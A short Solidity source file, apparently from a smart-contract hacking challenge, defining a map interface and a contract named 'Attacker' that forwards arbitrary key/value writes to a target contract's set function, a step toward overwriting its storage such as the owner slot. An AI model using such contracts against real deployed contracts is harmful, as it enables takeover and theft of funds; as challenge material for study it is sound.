pragma solidity ^0.4.24;

interface IMap {
    function set(uint256 key, uint256 value) external;
    function get(uint256 key) external view returns (uint256);
    function owner() external view returns (address);
}

contract Attacker {
    IMap public target;

    constructor(address _target) public {
        target = IMap(_target);
    }

    function write(uint256 key, uint256 value) external {
        target.set(key, value);
    }
}
